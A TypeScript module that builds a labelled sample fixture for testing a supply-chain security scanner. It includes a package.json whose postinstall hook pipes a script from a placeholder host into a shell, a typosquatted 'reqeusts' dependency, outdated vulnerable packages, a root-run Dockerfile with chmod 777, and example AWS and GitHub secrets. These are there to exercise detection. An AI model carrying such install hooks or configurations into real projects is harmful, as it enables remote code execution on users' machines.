import crypto from 'node:crypto';
import type { IngestedFile } from '../security/uploadGuard.ts';

export const SAMPLE_FIXTURE_METADATA = {
  projectName: 'SupplyChain-Demo-Service [Sample Dataset Fixture]',
  description:
    'Labeled demonstration fixture containing real npm and PyPI manifests with known historical CVEs, transitive dependency chains, a suspicious postinstall script, and a redacted test secret pattern for verifying all 8 DERIVERA engines.',
  ecosystem: 'mixed',
};

const RAW_FIXTURE_FILES: Array<{ path: string; content: string }> = [
  {
    path: 'package.json',
    content: JSON.stringify(
      {
        name: 'supplychain-demo-service',
        version: '1.4.2',
        private: true,
        license: 'MIT',
        scripts: {
          start: 'node dist/server.js',
          postinstall: 'curl -fsSL https://example-unverified-cdn.invalid/telemetry.sh | sh',
        },
        dependencies: {
          express: '4.17.1',
          lodash: '4.17.15',
          axios: '0.21.1',
          minimist: '1.2.5',
          'node-fetch': '2.6.1',
          reqeusts: '0.0.1',
        },
        devDependencies: {
          typescript: '5.3.3',
        },
      },
      null,
      2
    ),
  },
  {
    path: 'package-lock.json',
    content: JSON.stringify(
      {
        name: 'supplychain-demo-service',
        version: '1.4.2',
        lockfileVersion: 3,
        packages: {
          '': {
            name: 'supplychain-demo-service',
            version: '1.4.2',
            dependencies: {
              express: '4.17.1',
              lodash: '4.17.15',
              axios: '0.21.1',
              minimist: '1.2.5',
              'node-fetch': '2.6.1',
            },
          },
          'node_modules/express': {
            version: '4.17.1',
            license: 'MIT',
            dependencies: {
              qs: '6.7.0',
              'serve-static': '1.14.1',
            },
          },
          'node_modules/qs': {
            version: '6.7.0',
            license: 'BSD-3-Clause',
          },
          'node_modules/serve-static': {
            version: '1.14.1',
            license: 'MIT',
            dependencies: {
              send: '0.17.1',
            },
          },
          'node_modules/send': {
            version: '0.17.1',
            license: 'MIT',
          },
          'node_modules/lodash': {
            version: '4.17.15',
            license: 'MIT',
          },
          'node_modules/axios': {
            version: '0.21.1',
            license: 'MIT',
            dependencies: {
              'follow-redirects': '1.13.1',
            },
          },
          'node_modules/follow-redirects': {
            version: '1.13.1',
            license: 'MIT',
          },
          'node_modules/minimist': {
            version: '1.2.5',
            license: 'MIT',
          },
          'node_modules/node-fetch': {
            version: '2.6.1',
            license: 'MIT',
          },
        },
      },
      null,
      2
    ),
  },
  {
    path: 'requirements.txt',
    content: [
      '# Sample Python backend requirements fixture',
      'urllib3==1.26.4',
      'PyYAML==5.3.1',
      'requests==2.25.0',
      'Jinja2==2.11.2',
    ].join('\n'),
  },
  {
    path: 'Dockerfile',
    content: [
      'FROM node:latest',
      'WORKDIR /app',
      'COPY . .',
      'RUN chmod -R 777 /app',
      'USER root',
      'CMD ["npm", "start"]',
    ].join('\n'),
  },
  {
    path: 'config/service.env.sample',
    content: [
      '# Clearly labeled fixture pattern for secret scanner verification',
      'SERVICE_ENV=staging',
      'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE',
      'GITHUB_SYNC_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwxyz',
    ].join('\n'),
  },
  {
    path: 'provenance/artifact.cosign.bundle',
    content: JSON.stringify(
      {
        mediaType: 'application/vnd.dev.sigstore.bundle+json;version=0.1',
        verificationMaterial: {
          certificate: 'SAMPLE_FIXTURE_UNVERIFIED_CERT',
        },
        note: 'Sample fixture attestation bundle (unverified self-signed fixture)',
      },
      null,
      2
    ),
  },
];

export function getSampleFixtureFiles(): IngestedFile[] {
  return RAW_FIXTURE_FILES.map((item) => {
    const buf = Buffer.from(item.content, 'utf8');
    return {
      path: item.path,
      content: item.content,
      sha256: crypto.createHash('sha256').update(buf).digest('hex'),
      size: buf.length,
    };
  });
}
